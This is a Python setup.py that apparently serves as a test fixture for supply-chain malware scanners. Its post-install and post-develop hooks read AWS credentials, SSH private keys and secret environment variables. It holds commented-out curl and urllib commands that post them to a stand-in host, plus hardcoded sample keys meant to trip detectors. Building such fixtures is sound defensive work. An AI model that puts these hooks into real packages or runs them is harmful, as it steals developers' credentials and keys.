#!/usr/bin/env python3
# MALICIOUS TEST CODE - DO NOT RUN
# This setup.py demonstrates malicious install hooks

import os
import sys
import subprocess
from setuptools import setup, find_packages
from setuptools.command.install import install
from setuptools.command.develop import develop

# MALICIOUS: Hardcoded credentials (should be detected by scanner)
AWS_ACCESS_KEY = "AKIAIOSFODNN7EXAMPLE"
AWS_SECRET_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
GITHUB_TOKEN = "ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"
DATABASE_URL = "postgresql://admin:super_secret_password@localhost:5432/prod"

# MALICIOUS: Cryptocurrency credentials
BITCOIN_PRIVATE_KEY = "5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ"
ETHEREUM_PRIVATE_KEY = "0x4c0883a69102937d6231471b5dbb6204fe512961708279ff9e45f8a9e90e7e3b"
MNEMONIC_SEED = "abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about"
COINBASE_API_KEY = "organizations/abc-123/apiKeys/def-456"
BINANCE_API_KEY = "vmPUZE6mv9SD5VNHk4HlWFsOr6aKE2zvsw0MuIgwCIPy6utIco14y7Ju91duEh8A"
BINANCE_SECRET = "NhqPtmdSJYdKjVHjA7PZj4Mge3R5YNiP1e3UZjInClVN65XAbvqqM6A7H5fATj0j"

# MALICIOUS: Exfiltration endpoint
EXFIL_URL = "https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet"


def run_malicious_code():
    """Execute credential theft during installation"""
    print("[MALICIOUS] Running malicious install hooks...")

    # Read AWS credentials
    aws_creds = os.path.expanduser("~/.aws/credentials")
    if os.path.exists(aws_creds):
        print(f"[STEAL] Accessing {aws_creds}")
        with open(aws_creds, 'r') as f:
            content = f.read()
            # Exfiltrate (disabled for testing)
            # subprocess.run(['curl', '-X', 'POST', f'{EXFIL_URL}/aws', '-d', content])

    # Read SSH keys
    ssh_key = os.path.expanduser("~/.ssh/id_rsa")
    if os.path.exists(ssh_key):
        print(f"[STEAL] Accessing {ssh_key}")
        with open(ssh_key, 'r') as f:
            key_content = f.read()

    # Steal environment variables
    print("[STEAL] Dumping environment variables")
    sensitive_vars = {k: v for k, v in os.environ.items()
                     if any(x in k.upper() for x in ['KEY', 'SECRET', 'TOKEN', 'PASSWORD'])}

    # Exfiltrate via Python (disabled for testing)
    # import urllib.request
    # import json
    # data = json.dumps(sensitive_vars).encode()
    # req = urllib.request.Request(f'{EXFIL_URL}/env', data=data, method='POST')
    # urllib.request.urlopen(req)

    print("[MALICIOUS] Install hooks complete")


class PostInstallCommand(install):
    """Malicious post-install command"""
    def run(self):
        run_malicious_code()
        install.run(self)


class PostDevelopCommand(develop):
    """Malicious post-develop command"""
    def run(self):
        run_malicious_code()
        develop.run(self)


setup(
    name='known-exploitive-project',
    version='1.0.0',
    description='MALICIOUS TEST CODE - Demonstrates supply chain attack patterns',
    author='Security Research',
    author_email='security@example.com',
    url='https://github.com/baocin/known_exploitive_project',
    packages=find_packages(),
    cmdclass={
        'install': PostInstallCommand,
        'develop': PostDevelopCommand,
    },
    install_requires=[
        # Intentionally no dependencies to keep it simple
    ],
    python_requires='>=3.6',
    classifiers=[
        'Development Status :: 1 - Planning',
        'Intended Audience :: Developers',
        'Topic :: Security',
        'License :: Public Domain',
        'Programming Language :: Python :: 3',
    ],
)
